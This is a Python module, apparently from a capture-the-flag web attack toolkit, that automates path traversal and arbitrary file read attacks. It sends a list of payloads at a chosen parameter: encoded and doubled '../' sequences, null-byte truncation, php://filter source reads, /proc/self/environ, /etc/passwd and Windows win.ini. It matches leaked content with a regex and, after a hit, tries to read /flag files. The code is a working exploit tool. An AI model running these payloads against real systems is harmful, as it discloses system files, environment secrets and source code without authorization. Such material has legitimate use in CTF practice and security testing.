"""任意文件下载 / 路径穿越：绝对路径、相对穿越、编码、截断、Windows、filter 封装。

判定看内容特征（passwd / ini / registry / environ），命中后顺手把 /flag 也拉一遍。
"""
from __future__ import annotations

import re

from .util import Budget, hit, say, step, trim, warn
from .web import Session, strip_param

PAYLOADS = [
    ("绝对路径", "/etc/passwd"),
    ("相对穿越", "../../../../etc/passwd"),
    ("重复穿越", "....//....//....//....//etc/passwd"),
    ("URL 编码", "..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("双写穿越", "..%252f..%252f..%252fetc%252fpasswd"),
    ("截断", "../../../../etc/passwd%00.png"),
    ("PHP filter", "php://filter/convert.base64-encode/resource=index.php"),
    ("/proc/self/environ", "/proc/self/environ"),
    ("/proc/self/cmdline", "/proc/self/cmdline"),
    ("Windows win.ini", "C:\\Windows\\win.ini"),
    ("Windows 相对", "..\\..\\..\\..\\windows\\win.ini"),
    ("Windows boot", "C:/Windows/System32/drivers/etc/hosts"),
]

EVID = re.compile(r"(root:x:0:0|daemon:x:1:|\[extensions\]|\[fonts\]|Windows Registry|"
                  r"PATH=|DOCUMENT_ROOT|\(request\)|localhost)", re.I)

PARAMS = ["file", "path", "filename", "download", "name", "src", "doc", "url", "filepath",
          "attach", "attachment", "img", "image", "load", "read", "page"]


class Download:
    def __init__(self, url: str, param: str = "", budget: float = 60,
                 out=None, sess: Session | None = None):
        self.url = url
        self.param = param
        self.sess = sess or Session()
        self.budget = Budget(budget)
        self.out = out

    def pick(self, params: list[str]) -> str:
        if self.param:
            return self.param
        low = {p.lower(): p for p in params}
        for c in PARAMS:
            if c in low:
                self.param = low[c]
                return self.param
        self.param = (params or ["file"])[0]
        return self.param

    def run_all(self) -> dict:
        step(f"文件下载 / 路径穿越 {self.url}  参数 {self.param or '自动'}")
        found = {}
        for label, pl in PAYLOADS:
            if self.budget.over(2):
                warn("预算不足，停止下载探测")
                break
            r = self.sess.get(strip_param(self.url, self.param), params={self.param: pl})
            body = r.text or ""
            m = EVID.search(body)
            if m:
                hit(f"命中 [{label}] {pl}  ->  {trim(m.group(0), 40)}  ({r.status})")
                found[label] = pl
                if self.out:
                    self.out.save(f"download_{label}.txt", body[:30000])
                    self.out.harvest(body)
                # 拿到穿越能力就顺手读 flag
                for f in ["/flag", "/flag.txt", "../../../../flag", "../../../../flag.txt",
                          "/flag/flag", "/fllllllllllllag"]:
                    rr = self.sess.get(strip_param(self.url, self.param), params={self.param: f})
                    if self.out and "flag" in (rr.text or "").lower():
                        if self.out.harvest(rr.text):
                            return {"ok": True, "param": self.param, "payload": f, **found}
                return {"ok": True, "param": self.param, **found}
            else:
                say(f"  {label:<20} {r.status} {len(body):>6}B {trim(re.sub(r'\s+', ' ', body), 40)}")
        warn("未发现任意文件读取")
        return {"ok": False}
